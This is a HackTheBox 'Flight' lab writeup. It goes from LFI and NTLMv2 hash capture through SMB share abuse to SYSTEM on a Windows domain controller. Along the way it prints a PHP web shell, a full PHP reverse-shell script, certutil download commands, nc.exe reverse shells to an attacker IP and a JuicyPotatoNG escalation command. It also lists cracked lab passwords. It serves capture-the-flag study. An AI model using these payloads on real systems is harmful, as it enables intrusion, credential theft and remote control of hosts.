---
description: >-
  Flight HackTheBox Windows hard writeup covering LFI, NTLMv2 capture, SMB share
  abuse, and initial access.
icon: microsoft
---

# Flight HackTheBox Writeup: LFI, NTLM Capture and SMB Web Shell

{% embed url="https://app.hackthebox.com/machines/Flight" %}

This writeup documents the path to initial access on Flight.

{% hint style="warning" %}
**Skills:**

* Virtual-host discovery and Windows local file inclusion
* NTLMv2 capture, offline cracking, and credential reuse
* Writable SMB shares and PHP web-shell deployment
{% endhint %}

## Reconnaissance

Create a dedicated workspace and verify connectivity to the target.

{% code overflow="wrap" %}
```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.228.120
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2522).png" alt=""><figcaption></figcaption></figure>

Run a full TCP scan to identify exposed services.

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.228.120 -oG allPorts
```
{% endcode %}

> 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49695,53905

<figure><img src="../../.gitbook/assets/image (2526).png" alt=""><figcaption></figcaption></figure>

Run service and version detection against the discovered ports.

{% code overflow="wrap" %}
```bash
nmap -sCV -Pn -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49695,53905 10.129.228.120 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2661).png" alt=""><figcaption></figcaption></figure>

The SMB service identifies the Active Directory domain as `flight.htb`.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120
```
{% endcode %}

Add the domain to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo '10.129.228.120 flight.htb' >> /etc/hosts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2548).png" alt=""><figcaption></figcaption></figure>

The primary virtual host does not expose an immediate attack surface.

<figure><img src="../../.gitbook/assets/image (2558).png" alt=""><figcaption></figcaption></figure>

Enumerate virtual hosts to find additional web applications. This reveals `school.flight.htb`.

{% code overflow="wrap" %}
```bash
gobuster vhost -u "flight.htb" -w `fzf-wordlists` --append-domain -t 50
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2550).png" alt=""><figcaption></figcaption></figure>

Add the discovered virtual host to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo '10.129.228.120 school.flight.htb flight.htb' >> /etc/hosts
```
{% endcode %}

The new virtual host exposes a school website.

<figure><img src="../../.gitbook/assets/image (2567).png" alt=""><figcaption></figcaption></figure>

The `view` parameter selects the page to load.

{% code overflow="wrap" %}
```bash
index.php?view=about.html
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2614).png" alt=""><figcaption></figcaption></figure>

Supplying an absolute Windows path confirms a local file inclusion vulnerability.

```bash
index.php?view=c:/WINDOWS/system32/drivers/etc/hosts
```

<figure><img src="../../.gitbook/assets/image (2620).png" alt=""><figcaption></figcaption></figure>

The same vulnerability can read Apache log files.

{% code overflow="wrap" %}
```bash
view=C:/xampp/apache/logs/error.log
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2621).png" alt=""><figcaption></figcaption></figure>

Attempt log poisoning by sending PHP code in the `User-Agent` header.

{% code overflow="wrap" %}
```bash
curl -A '<?php system($_GET["cmd"]); ?>' "http://school.flight.htb/thispagedoesnotexist"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2623).png" alt=""><figcaption></figcaption></figure>

The payload reaches the log, but inclusion does not execute the PHP code.

{% code overflow="wrap" %}
```bash
index.php?view=C:/xampp/apache/logs/access.log&cmd=whoami
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2628).png" alt=""><figcaption></figcaption></figure>

Force an SMB authentication attempt by loading a nonexistent UNC path. Start Responder first.

{% code overflow="wrap" %}
```bash
responder -I tun0
```
{% endcode %}

Request a nonexistent resource from the attacking host.

{% code overflow="wrap" %}
```bash
index.php?view=//10.10.15.2/iwdijdidwijdw
```
{% endcode %}

Responder captures an NTLMv2 hash.

<figure><img src="../../.gitbook/assets/image (2631).png" alt=""><figcaption></figcaption></figure>

Crack the captured hash with John the Ripper.

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

* svc\_apache
* S@Ss!K@\*t13

<figure><img src="../../.gitbook/assets/image (2632).png" alt=""><figcaption></figcaption></figure>

Use the recovered `svc_apache` credentials to enumerate domain users.

{% code overflow="wrap" %}
```bash
rpcclient -U 'svc_apache%S@Ss!K@*t13' 10.129.228.120 -c 'enumdomusers'  | grep -oP '\[.*?\]' | grep -v '0x' | tr -d '[]'
```
{% endcode %}

> Administrator\
> Guest\
> krbtgt\
> S.Moon\
> R.Cold\
> G.Lors\
> L.Kein\
> M.Gold\
> C.Bum\
> W.Walker\
> I.Francis\
> D.Truff\
> V.Stevens\
> svc\_apache\
> O.Possum

<figure><img src="../../.gitbook/assets/image (2634).png" alt=""><figcaption></figcaption></figure>

Enumerate the SMB shares available to `svc_apache`.

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.228.120 -u 'svc_apache' -p 'S@Ss!K@*t13'
```
{% endcode %}

* Web
* Users
* Shared

<figure><img src="../../.gitbook/assets/image (2637).png" alt=""><figcaption></figcaption></figure>

Download the available share contents for offline review.

{% code overflow="wrap" %}
```bash
smbclient --user "svc_apache" --password 'S@Ss!K@*t13' "//10.129.228.120/Web" -c 'prompt OFF; recurse ON; mget *'

smbclient --user "svc_apache" --password 'S@Ss!K@*t13' "//10.129.228.120/Users" -c 'prompt OFF; recurse ON; mget *'

smbclient --user "svc_apache" --password 'S@Ss!K@*t13' "//10.129.228.120/Shared" -c 'prompt OFF; recurse ON; mget *'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2653).png" alt=""><figcaption></figcaption></figure>

The downloaded files do not contain useful data.

The `svc_apache` account has limited access.

Test the recovered password against the enumerated users.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120 -u users.txt -p 'S@Ss!K@*t13' --continue-on-success
```
{% endcode %}

The password is reused by the `S.Moon` account.

<figure><img src="../../.gitbook/assets/image (2660).png" alt=""><figcaption></figcaption></figure>

`smbmap` reports read-only access for this account.

{% code overflow="wrap" %}
```bash
smbmap -H flight.htb -u s.moon -p 'S@Ss!K@*t13'      
```
{% endcode %}

However, NetExec reports write access to the `Shared` folder.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120 -u s.moon -p 'S@Ss!K@*t13' --shares
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2703).png" alt=""><figcaption></figcaption></figure>

### Capturing credentials through a writable SMB share

Use `ntlm_theft` to generate files that trigger NTLM authentication when opened.

{% embed url="https://github.com/Greenwolf/ntlm_theft" %}

Generate files that point to the Responder listener.

{% code overflow="wrap" %}
```bash
python3 ntlm_theft.py -g all -s 10.10.15.2 -f test
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2711).png" alt=""><figcaption></figcaption></figure>

Connect to the writable `Shared` share as `S.Moon`.

{% code overflow="wrap" %}
```bash
smbclient --user 's.moon' --password 'S@Ss!K@*t13' "//10.129.228.120/Shared"
```
{% endcode %}

Start Responder and wait for a victim to open an uploaded file.

{% code overflow="wrap" %}
```bash
responder -I tun0
```
{% endcode %}

Upload the generated files from the `test` directory.

{% code overflow="wrap" %}
```bash
mput * 

y
y
y
y
```
{% endcode %}

Some generated files upload successfully, while others are blocked.

<figure><img src="../../.gitbook/assets/image (2714).png" alt=""><figcaption></figcaption></figure>

Responder receives an NTLMv2 hash for `c.bum`.

{% code overflow="wrap" %}
```
c.bum::flight.htb:1122334455667788:6AF00B5057024CB0853C8ED5842BBC31:0101000000000000007F3509B972DD012ABD7ABD557525FE00000000020008004A00320054004C0001001E00570049004E002D005100480039003100320034003400580042004C004B0004003400570049004E002D005100480039003100320034003400580042004C004B002E004A00320054004C002E004C004F00430041004C00030014004A00320054004C002E004C004F00430041004C00050014004A00320054004C002E004C004F00430041004C0007000800007F3509B972DD01060004000200000008003000300000000000000000000000003000004AEC1ACDDE424A0FCBDAE7D10C361FE659D644F3E0204DE1C86B804A9FFF624D0A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E00310030002E00310035002E0032000000000000000000
```
{% endcode %}

Crack the captured hash.

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash2
```
{% endcode %}

The recovered password is `Tikkycoll_431012284`.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120 -u c.bum -p 'Tikkycoll_431012284'
```
{% endcode %}

The `c.bum` account has write access to the `Web` share.

{% code overflow="wrap" %}
```bash
smbmap -H flight.htb -u c.bum -p 'Tikkycoll_431012284'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2725).png" alt=""><figcaption></figcaption></figure>

Create a simple PHP web shell.

{% code overflow="wrap" %}
```bash
<?php if(isset($_REQUEST['cmd'])){ echo '<pre>'; $cmd = ($_REQUEST['cmd']); system($cmd); echo '</pre>'; die; }?>
```
{% endcode %}

Connect to the share and upload the web shell.

{% code overflow="wrap" %}
```bash
smbclient --user 'c.bum' --password 'Tikkycoll_431012284' "//10.129.228.120/web"
cd flight.htb
put cmd.php
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2760).png" alt=""><figcaption></figcaption></figure>

The uploaded file provides remote command execution.

{% code overflow="wrap" %}
```bash
http://flight.htb/cmd.php?cmd=whoami
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2769).png" alt=""><figcaption></figcaption></figure>

### Initial access

Upload a PHP reverse shell to obtain an interactive session.

{% hint style="warning" %}
The source below retains its original callback settings. Update the address and port before uploading it.
{% endhint %}

{% code overflow="wrap" %}
```bash
<?php
// Copyright (c) 2020 Ivan Šincek
// v2.6
// Requires PHP v5.0.0 or greater.
// Works on Linux OS, macOS, and Windows OS.
// See the original script at https://github.com/pentestmonkey/php-reverse-shell.
class Shell {
    private $addr  = null;
    private $port  = null;
    private $os    = null;
    private $shell = null;
    private $descriptorspec = array(
        0 => array('pipe', 'r'), // shell can read from STDIN
        1 => array('pipe', 'w'), // shell can write to STDOUT
        2 => array('pipe', 'w')  // shell can write to STDERR
    );
    private $buffer = 1024;  // read/write buffer size
    private $clen   = 0;     // command length
    private $error  = false; // stream read/write error
    private $sdump  = true;  // script's dump
    public function __construct($addr, $port) {
        $this->addr = $addr;
        $this->port = $port;
    }
    private function detect() {
        $detected = true;
        $os = PHP_OS;
        if (stripos($os, 'LINUX') !== false || stripos($os, 'DARWIN') !== false) {
            $this->os    = 'LINUX';
            $this->shell = '/bin/sh';
        } else if (stripos($os, 'WINDOWS') !== false || stripos($os, 'WINNT') !== false || stripos($os, 'WIN32') !== false) {
            $this->os    = 'WINDOWS';
            $this->shell = 'cmd.exe';
        } else {
            $detected = false;
            echo "SYS_ERROR: Underlying operating system is not supported, script will now exit...\n";
        }
        return $detected;
    }
    private function daemonize() {
        $exit = false;
        if (!function_exists('pcntl_fork')) {
            echo "DAEMONIZE: pcntl_fork() does not exists, moving on...\n";
        } else if (($pid = @pcntl_fork()) < 0) {
            echo "DAEMONIZE: Cannot fork off the parent process, moving on...\n";
        } else if ($pid > 0) {
            $exit = true;
            echo "DAEMONIZE: Child process forked off successfully, parent process will now exit...\n";
            // once daemonized, you will actually no longer see the script's dump
        } else if (posix_setsid() < 0) {
            echo "DAEMONIZE: Forked off the parent process but cannot set a new SID, moving on as an orphan...\n";
        } else {
            echo "DAEMONIZE: Completed successfully!\n";
        }
        return $exit;
    }
    private function settings() {
        @error_reporting(0);
        @set_time_limit(0); // do not impose the script execution time limit
        @umask(0); // set the file/directory permissions - 666 for files and 777 for directories
    }
    private function dump($data) {
        if ($this->sdump) {
            $data = str_replace('<', '&lt;', $data);
            $data = str_replace('>', '&gt;', $data);
            echo $data;
        }
    }
    private function read($stream, $name, $buffer) {
        if (($data = @fread($stream, $buffer)) === false) { // suppress an error when reading from a closed blocking stream
            $this->error = true;                            // set the global error flag
            echo "STRM_ERROR: Cannot read from {$name}, script will now exit...\n";
        }
        return $data;
    }
    private function write($stream, $name, $data) {
        if (($bytes = @fwrite($stream, $data)) === false) { // suppress an error when writing to a closed blocking stream
            $this->error = true;                            // set the global error flag
            echo "STRM_ERROR: Cannot write to {$name}, script will now exit...\n";
        }
        return $bytes;
    }
    // read/write method for non-blocking streams
    private function rw($input, $output, $iname, $oname) {
        while (($data = $this->read($input, $iname, $this->buffer)) && $this->write($output, $oname, $data)) {
            if ($this->os === 'WINDOWS' && $oname === 'STDIN') { $this->clen += strlen($data); } // calculate the command length
            $this->dump($data); // script's dump
        }
    }
    // read/write method for blocking streams (e.g. for STDOUT and STDERR on Windows OS)
    // we must read the exact byte length from a stream and not a single byte more
    private function brw($input, $output, $iname, $oname) {
        $size = fstat($input)['size'];
        if ($this->os === 'WINDOWS' && $iname === 'STDOUT' && $this->clen) {
            // for some reason Windows OS pipes STDIN into STDOUT
            // we do not like that
            // so we need to discard the data from the stream
            while ($this->clen > 0 && ($bytes = $this->clen >= $this->buffer ? $this->buffer : $this->clen) && $this->read($input, $iname, $bytes)) {
                $this->clen -= $bytes;
                $size -= $bytes;
            }
        }
        while ($size > 0 && ($bytes = $size >= $this->buffer ? $this->buffer : $size) && ($data = $this->read($input, $iname, $bytes)) && $this->write($output, $oname, $data)) {
            $size -= $bytes;
            $this->dump($data); // script's dump
        }
    }
    public function run() {
        if ($this->detect() && !$this->daemonize()) {
            $this->settings();

            // ----- SOCKET BEGIN -----
            $socket = @fsockopen($this->addr, $this->port, $errno, $errstr, 30);
            if (!$socket) {
                echo "SOC_ERROR: {$errno}: {$errstr}\n";
            } else {
                stream_set_blocking($socket, false); // set the socket stream to non-blocking mode | returns 'true' on Windows OS

                // ----- SHELL BEGIN -----
                $process = @proc_open($this->shell, $this->descriptorspec, $pipes, null, null);
                if (!$process) {
                    echo "PROC_ERROR: Cannot start the shell\n";
                } else {
                    foreach ($pipes as $pipe) {
                        stream_set_blocking($pipe, false); // set the shell streams to non-blocking mode | returns 'false' on Windows OS
                    }

                    // ----- WORK BEGIN -----
                    $status = proc_get_status($process);
                    @fwrite($socket, "SOCKET: Shell has connected! PID: {$status['pid']}\n");
                    do {
                        $status = proc_get_status($process);
                        if (feof($socket)) { // check for end-of-file on SOCKET
                            echo "SOC_ERROR: Shell connection has been terminated\n"; break;
                        } else if (feof($pipes[1]) || !$status['running']) {                 // check for end-of-file on STDOUT or if process is still running
                            echo "PROC_ERROR: Shell process has been terminated\n";   break; // feof() does not work with blocking streams
                        }                                                                    // use proc_get_status() instead
                        $streams = array(
                            'read'   => array($socket, $pipes[1], $pipes[2]), // SOCKET | STDOUT | STDERR
                            'write'  => null,
                            'except' => null
                        );
                        $num_changed_streams = @stream_select($streams['read'], $streams['write'], $streams['except'], 0); // wait for stream changes | will not wait on Windows OS
                        if ($num_changed_streams === false) {
                            echo "STRM_ERROR: stream_select() failed\n"; break;
                        } else if ($num_changed_streams > 0) {
                            if ($this->os === 'LINUX') {
                                if (in_array($socket  , $streams['read'])) { $this->rw($socket  , $pipes[0], 'SOCKET', 'STDIN' ); } // read from SOCKET and write to STDIN
                                if (in_array($pipes[2], $streams['read'])) { $this->rw($pipes[2], $socket  , 'STDERR', 'SOCKET'); } // read from STDERR and write to SOCKET
                                if (in_array($pipes[1], $streams['read'])) { $this->rw($pipes[1], $socket  , 'STDOUT', 'SOCKET'); } // read from STDOUT and write to SOCKET
                            } else if ($this->os === 'WINDOWS') {
                                // order is important
                                if (in_array($socket, $streams['read'])/*------*/) { $this->rw ($socket  , $pipes[0], 'SOCKET', 'STDIN' ); } // read from SOCKET and write to STDIN
                                if (($fstat = fstat($pipes[2])) && $fstat['size']) { $this->brw($pipes[2], $socket  , 'STDERR', 'SOCKET'); } // read from STDERR and write to SOCKET
                                if (($fstat = fstat($pipes[1])) && $fstat['size']) { $this->brw($pipes[1], $socket  , 'STDOUT', 'SOCKET'); } // read from STDOUT and write to SOCKET
                            }
                        }
                    } while (!$this->error);
                    // ------ WORK END ------

                    foreach ($pipes as $pipe) {
                        fclose($pipe);
                    }
                    proc_close($process);
                }
                // ------ SHELL END ------

                fclose($socket);
            }
            // ------ SOCKET END ------

        }
    }
}
echo '<pre>';
// change the host address and/or port number as necessary
$sh = new Shell('127.0.0.1', 9000);
$sh->run();
unset($sh);
// garbage collector requires PHP v5.3.0 or greater
// @gc_collect_cycles();
echo '</pre>';
?>
```
{% endcode %}

Start a listener on port `4444`.

{% code overflow="wrap" %}
```bash
rlwrap -nvlp 4444
```
{% endcode %}

The reverse shell provides initial access to the target.

<figure><img src="../../.gitbook/assets/image (2770).png" alt=""><figcaption></figcaption></figure>

Enumerate listening TCP ports from the compromised host.

{% code overflow="wrap" %}
```bash
netstat -ano -p tcp | findstr "0.0.0.0"
```
{% endcode %}

The host exposes an internal service on port `8000`.

<figure><img src="../../.gitbook/assets/image (18).png" alt=""><figcaption></figcaption></figure>

Download Chisel on the attacking host.

{% code overflow="wrap" %}
```bash
wget https://github.com/jpillora/chisel/releases/download/v1.12.0/chisel_1.12.0_windows_amd64.zip

unzip chisel_1.12.0_windows_amd64.zip
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Transfer Chisel to the compromised host.

{% code overflow="wrap" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:1234/chisel.exe" "C:\Temp\chisel.exe"
```
{% endcode %}

Create a reverse tunnel to access port `8000`.

Start the Chisel server on the attacking host.

{% code overflow="wrap" %}
```bash
chisel server -p 8888 -reverse
```
{% endcode %}

Start the Chisel client on the compromised host.

{% code overflow="wrap" %}
```bash
.\chisel.exe client 10.10.15.2:8888 R:8081:127.0.0.1:8000
```
{% endcode %}

Browse to `http://127.0.0.1:8081/` to access the forwarded service.

<figure><img src="../../.gitbook/assets/image (2) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The exposed application enables the next lateral movement step.

### Lateral Movement to c.bum with RunasCs <a href="#id-2080" id="id-2080"></a>

A shell as `svc_apache` is useful but we need c.bum's context. Windows doesn't have `su` — but **RunasCs** can spawn a new process as a different user and redirect output to a listener:

{% code overflow="wrap" %}
```bash
wget https://raw.githubusercontent.com/antonioCoco/RunasCs/refs/heads/master/Invoke-RunasCs.ps1

cp /opt/lists/seclists/Web-Shells/FuzzDB/nc.exe .
python3 -m http.server 8000
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```powershell
certutil -urlcache -split -f "http://10.10.15.2:8000/Invoke-RunasCs.ps1" "C:\Temp\Invoke-RunasCs.ps1"
certutil -urlcache -split -f "http://10.10.15.2:8000/nc.exe" "C:\Temp\nc.exe"
Import-Module ./Invoke-RunasCs.ps1
```
{% endcode %}

Use RunasCs to start a reverse shell as `c.bum`.

Start a listener on port `3344`.

{% code overflow="wrap" %}
```bash
rlwrap nc -nvlp 3344
```
{% endcode %}

{% code overflow="wrap" %}
```bash
Invoke-RunasCs -Username c.bum -Password 'Tikkycoll_431012284' -Command powershell.exe -Remote 10.10.15.2:3344
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (4) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The new session runs as `c.bum` and retrieves the user flag.

<figure><img src="../../.gitbook/assets/image (5) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:8000/cmd.aspx" "C:\Inetpub\development\cmd.aspx"
```
{% endcode %}

Upload an ASPX payload to the `development` directory. It runs as `DefaultAppPool`.

{% code overflow="wrap" %}
```bash
/c whoami
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (6) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

The `DefaultAppPool` identity has `SeImpersonatePrivilege`.

{% code overflow="wrap" %}
```bash
/c whoami /all
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (7) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

Start a listener for the next reverse shell.

{% code overflow="wrap" %}
```bash
rlwrap nc -nvlp 7777
```
{% endcode %}

Execute the following command through the ASPX shell to obtain a reverse shell as `DefaultAppPool`.

{% code overflow="wrap" %}
```bash
/c C:\temp\nc.exe -e cmd 10.10.15.2 7777
```
{% endcode %}

The listener receives the reverse shell.

<figure><img src="../../.gitbook/assets/image (2771).png" alt=""><figcaption></figcaption></figure>

### Privilege Escalation

Transfer JuicyPotatoNG to the `Temp` directory.

{% embed url="https://github.com/antonioCoco/JuicyPotatoNG/releases/tag/v1.1" %}

{% code overflow="wrap" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:8000/JuicyPotatoNG.exe" "C:\Temp\JuicyPotatoNG.exe"
```
{% endcode %}

Start a listener on port `443`.

{% code overflow="wrap" %}
```bash
rlwrap nc -nvlp 443
```
{% endcode %}

Run JuicyPotatoNG from the `DefaultAppPool` shell. The initial command explicitly requests COM port `1337`.

{% code overflow="wrap" %}
```bash
.\JuicyPotatoNG.exe -t * -p C:\Windows\System32\cmd.exe -a "/c C:\temp\nc.exe 10.10.15.2 443 -e cmd.exe" -l 1337
```
{% endcode %}

JuicyPotatoNG requests a different COM port.

<figure><img src="../../.gitbook/assets/image (2777).png" alt=""><figcaption></figcaption></figure>

Remove the `-l 1337` option and run the command again. JuicyPotatoNG selects a compatible port and returns a SYSTEM shell.

<figure><img src="../../.gitbook/assets/image (2784).png" alt=""><figcaption></figcaption></figure>

### Root Flag

The final shell runs as `NT AUTHORITY\SYSTEM` and provides the root flag.

<figure><img src="../../.gitbook/assets/image (2785).png" alt=""><figcaption></figcaption></figure>
